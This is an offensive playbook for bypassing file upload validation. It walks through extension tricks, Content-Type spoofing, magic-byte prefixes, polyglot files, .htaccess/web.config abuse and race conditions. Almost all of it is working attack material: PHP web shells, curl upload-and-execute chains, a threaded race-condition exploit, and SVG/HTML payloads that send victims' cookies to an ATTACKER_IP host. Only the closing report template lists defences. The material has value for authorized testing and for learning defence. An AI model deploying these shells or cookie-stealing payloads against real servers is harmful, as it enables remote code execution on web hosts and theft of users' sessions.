# File Upload Restriction Bypass

## Overview
File upload vulnerabilities arise when web applications fail to properly validate uploaded
files. This playbook covers extension manipulation, content-type spoofing, magic byte
injection, polyglot file creation (GIFAR), .htaccess upload abuse, and race condition
exploitation. Each technique targets a specific layer of the upload validation stack.

## Prerequisites
```bash
# On attacker — Kali Linux
sudo apt-get update && sudo apt-get install -y \
  burpsuite exiftool hexedit python3 curl php

mkdir -p /workspace/output/TARGET_upload
```

---

## Phase 1: Extension Manipulation

Bypass extension-based filters by abusing how servers parse filenames.

```bash
# Double extension
shell.php.jpg
shell.php.png
shell.php.gif
shell.php.txt

# Reverse double extension (Apache may parse .php if AddHandler is set)
shell.jpg.php
shell.png.php

# Case variation
shell.pHp
shell.PhP
shell.PHP
shell.Php5
shell.pHP7

# Null byte injection (older PHP < 5.3.4, Java)
shell.php%00.jpg
shell.php\x00.jpg
shell.php\0.jpg

# Dot and space tricks (Windows IIS)
shell.php.
shell.php...
shell.php   
shell.php;.jpg

# Alternative PHP extensions
shell.php3
shell.php4
shell.php5
shell.php7
shell.phtml
shell.phps
shell.phar

# Alternative ASP extensions
shell.asp
shell.aspx
shell.asa
shell.cer
shell.ashx

# Alternative JSP extensions
shell.jsp
shell.jspx
shell.jsw
shell.jsv

# Test each extension with a simple web shell
echo '<?php echo system($_GET["cmd"]); ?>' > /workspace/output/TARGET_upload/shell.php
# Create copies with various extensions
for ext in php php3 php5 phtml phar pHp Php; do
  cp /workspace/output/TARGET_upload/shell.php "/workspace/output/TARGET_upload/shell.$ext"
done
```

---

## Phase 2: Content-Type Spoofing

Many applications validate the Content-Type header but not the actual file content.

```bash
# Upload PHP shell with image Content-Type using curl
curl -X POST "http://TARGET/upload" \
  -F "file=@shell.php;type=image/jpeg" \
  -H "Cookie: session=COOKIE_VALUE" \
  -v 2>&1 | tee /workspace/output/TARGET_upload/upload_ct_jpeg.txt

# Common accepted Content-Types to try
# image/jpeg
# image/png
# image/gif
# application/octet-stream
# text/plain

# Using Burp Suite — intercept and modify
# 1. Upload a legitimate image file
# 2. Intercept the request in Burp
# 3. Replace the file content with PHP shell
# 4. Keep the original Content-Type: image/jpeg
# 5. Forward the request

# Curl examples for each Content-Type
curl -X POST "http://TARGET/upload" \
  -F "file=@shell.php;type=image/png;filename=shell.php" \
  -v 2>&1 | tee /workspace/output/TARGET_upload/upload_ct_png.txt

curl -X POST "http://TARGET/upload" \
  -F "file=@shell.php;type=image/gif;filename=avatar.php" \
  -v 2>&1 | tee /workspace/output/TARGET_upload/upload_ct_gif.txt

# Double Content-Type (some parsers use the first, some the last)
# Modify in Burp: add two Content-Type headers
```

---

## Phase 3: Magic Bytes Injection

Prepend valid file signatures (magic bytes) to bypass server-side file type detection.

```bash
# GIF magic bytes + PHP shell
printf 'GIF89a\n<?php system($_GET["cmd"]); ?>' > /workspace/output/TARGET_upload/shell.gif.php

# JPEG magic bytes + PHP shell
printf '\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00' > /workspace/output/TARGET_upload/shell.jpg.php
echo '<?php system($_GET["cmd"]); ?>' >> /workspace/output/TARGET_upload/shell.jpg.php

# PNG magic bytes + PHP shell
printf '\x89PNG\r\n\x1a\n' > /workspace/output/TARGET_upload/shell.png.php
echo '<?php system($_GET["cmd"]); ?>' >> /workspace/output/TARGET_upload/shell.png.php

# PDF magic bytes + PHP shell
printf '%%PDF-1.4\n<?php system($_GET["cmd"]); ?>' > /workspace/output/TARGET_upload/shell.pdf.php

# BMP magic bytes
printf 'BM' > /workspace/output/TARGET_upload/shell.bmp.php
echo '<?php system($_GET["cmd"]); ?>' >> /workspace/output/TARGET_upload/shell.bmp.php

# Verify magic bytes
file /workspace/output/TARGET_upload/shell.gif.php
# Output: GIF image data, version 89a ...
xxd /workspace/output/TARGET_upload/shell.gif.php | head -5

# Using exiftool to embed PHP in image metadata
exiftool -Comment='<?php system($_GET["cmd"]); ?>' legitimate.jpg
cp legitimate.jpg /workspace/output/TARGET_upload/exif_shell.php.jpg

# Embed in EXIF fields that survive image processing
exiftool -DocumentName='<?php system($_GET["cmd"]); ?>' /workspace/output/TARGET_upload/legit.jpg
```

---

## Phase 4: Polyglot Files (GIFAR and More)

Create files that are simultaneously valid as multiple file types.

```bash
# GIFAR — file that is both a valid GIF and a valid JAR/ZIP
# Step 1: Create a minimal GIF
printf 'GIF89a\x01\x00\x01\x00\x00\xff\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x00;' > /tmp/tiny.gif

# Step 2: Create a JAR with payload class
mkdir -p /tmp/gifar_build
echo 'public class Exploit { static { try { Runtime.getRuntime().exec("calc"); } catch(Exception e) {} } }' > /tmp/gifar_build/Exploit.java
javac /tmp/gifar_build/Exploit.java 2>/dev/null
cd /tmp/gifar_build && jar cf /tmp/payload.jar Exploit.class 2>/dev/null

# Step 3: Concatenate GIF + JAR
cat /tmp/tiny.gif /tmp/payload.jar > /workspace/output/TARGET_upload/gifar.gif

# PHP/JPEG polyglot using exiftool
cp legitimate.jpg /workspace/output/TARGET_upload/polyglot.php.jpg
exiftool -Comment='<?php system($_GET["cmd"]); __halt_compiler(); ?>' \
  /workspace/output/TARGET_upload/polyglot.php.jpg

# SVG with embedded JavaScript (often treated as "image")
cat > /workspace/output/TARGET_upload/payload.svg << 'SVGEOF'
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
  <script type="text/javascript">
    fetch('http://ATTACKER_IP:8080/steal?cookie='+document.cookie)
  </script>
  <circle cx="50" cy="50" r="40" fill="red"/>
</svg>
SVGEOF

# HTML file disguised as image
cat > /workspace/output/TARGET_upload/payload.html << 'HTMLEOF'
<html><body>
<script>fetch('http://ATTACKER_IP:8080/?c='+document.cookie)</script>
</body></html>
HTMLEOF
# Upload as: payload.html, payload.htm, payload.shtml
```

---

## Phase 5: .htaccess Upload Abuse

Upload a crafted .htaccess to make the server execute arbitrary extensions as PHP.

```bash
# .htaccess that makes .jpg files execute as PHP
cat > /workspace/output/TARGET_upload/.htaccess << 'HTEOF'
AddType application/x-httpd-php .jpg
AddType application/x-httpd-php .png
AddType application/x-httpd-php .gif
HTEOF

# Alternative — using AddHandler
cat > /workspace/output/TARGET_upload/.htaccess2 << 'HTEOF'
AddHandler php-script .txt
AddHandler php-script .jpg
HTEOF

# Alternative — using SetHandler for all files in directory
cat > /workspace/output/TARGET_upload/.htaccess3 << 'HTEOF'
SetHandler application/x-httpd-php
HTEOF

# Alternative — enable CGI execution
cat > /workspace/output/TARGET_upload/.htaccess4 << 'HTEOF'
Options +ExecCGI
AddHandler cgi-script .jpg
HTEOF

# Upload workflow:
# Step 1: Upload .htaccess
curl -X POST "http://TARGET/upload" \
  -F "file=@.htaccess;filename=.htaccess" \
  -H "Cookie: session=COOKIE_VALUE"

# Step 2: Upload shell with allowed extension
echo '<?php system($_GET["cmd"]); ?>' > /workspace/output/TARGET_upload/avatar.jpg
curl -X POST "http://TARGET/upload" \
  -F "file=@avatar.jpg;type=image/jpeg" \
  -H "Cookie: session=COOKIE_VALUE"

# Step 3: Execute
curl "http://TARGET/uploads/avatar.jpg?cmd=id" \
  | tee /workspace/output/TARGET_upload/rce_result.txt

# web.config for IIS (equivalent of .htaccess)
cat > /workspace/output/TARGET_upload/web.config << 'WCEOF'
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script, Write">
      <add name="web_config" path="*.jpg" verb="*"
           modules="IsapiModule"
           scriptProcessor="%windir%\system32\inetsrv\asp.dll"
           resourceType="Unspecified" />
    </handlers>
  </system.webServer>
</configuration>
WCEOF
```

---

## Phase 6: Race Condition Upload

Exploit the window between upload and validation/cleanup.

```bash
# Many apps upload first, validate second, then delete if invalid
# Exploit the race: access the file before validation completes

# Step 1: Create the malicious file
echo '<?php system($_GET["cmd"]); ?>' > /workspace/output/TARGET_upload/race_shell.php

# Step 2: Rapid upload + access loop
# Upload thread (using curl in a loop)
for i in $(seq 1 100); do
  curl -s -X POST "http://TARGET/upload" \
    -F "file=@race_shell.php;type=image/jpeg;filename=race_shell.php" \
    -H "Cookie: session=COOKIE_VALUE" &
done

# Access thread (try to hit the file before deletion)
for i in $(seq 1 500); do
  RESULT=$(curl -s "http://TARGET/uploads/race_shell.php?cmd=id" 2>/dev/null)
  if echo "$RESULT" | grep -q "uid="; then
    echo "[+] Race won! Output: $RESULT"
    echo "$RESULT" > /workspace/output/TARGET_upload/race_result.txt
    break
  fi
done

# Python-based race condition exploit (more precise timing)
python3 << 'PYEOF'
import threading, requests

url_upload = "http://TARGET/upload"
url_shell = "http://TARGET/uploads/race_shell.php?cmd=id"
cookies = {"session": "COOKIE_VALUE"}

def upload():
    with open("/workspace/output/TARGET_upload/race_shell.php", "rb") as f:
        requests.post(url_upload, files={"file": ("race_shell.php", f, "image/jpeg")}, cookies=cookies)

def access():
    for _ in range(100):
        r = requests.get(url_shell, cookies=cookies)
        if "uid=" in r.text:
            print(f"[+] Race won: {r.text.strip()}")
            with open("/workspace/output/TARGET_upload/race_result.txt", "w") as f:
                f.write(r.text)
            return

for _ in range(50):
    threading.Thread(target=upload).start()
    threading.Thread(target=access).start()
PYEOF
```

---

## Report Template

```bash
cat > /workspace/output/TARGET_upload/report.md << 'RPTEOF'
# File Upload Bypass — Engagement Report

## Target
- **Application:** http://TARGET
- **Upload Endpoint:** /api/upload
- **Upload Directory:** /uploads/
- **Server:** Apache 2.4 / PHP 8.1
- **Date:** $(date -u +"%Y-%m-%d %H:%M UTC")

## Bypass Techniques Successful

| # | Technique              | Payload                  | Result          |
|---|------------------------|--------------------------|-----------------|
| 1 | Double extension       | shell.php.jpg            | RCE as www-data |
| 2 | Content-Type spoof     | type=image/jpeg          | File accepted   |
| 3 | Magic bytes + ext      | GIF89a + PHP             | Bypassed check  |
| 4 | .htaccess upload       | AddType php .jpg         | Arbitrary PHP   |
| 5 | Race condition         | Upload + immediate GET   | Brief RCE window|

## Impact
- Remote code execution achieved via uploaded web shell
- Attacker can read/write files on the web server
- Potential lateral movement to database and internal networks

## Recommendations
1. Validate file content server-side using magic bytes AND extension AND MIME type
2. Store uploads outside the web root or on a separate storage service
3. Generate random filenames — never use user-supplied filenames
4. Strip metadata and re-encode images using libraries like ImageMagick (safely)
5. Disable script execution in upload directories via web server config
6. Implement file size limits and antivirus scanning on uploads
RPTEOF

echo "[+] Report saved to /workspace/output/TARGET_upload/report.md"
```
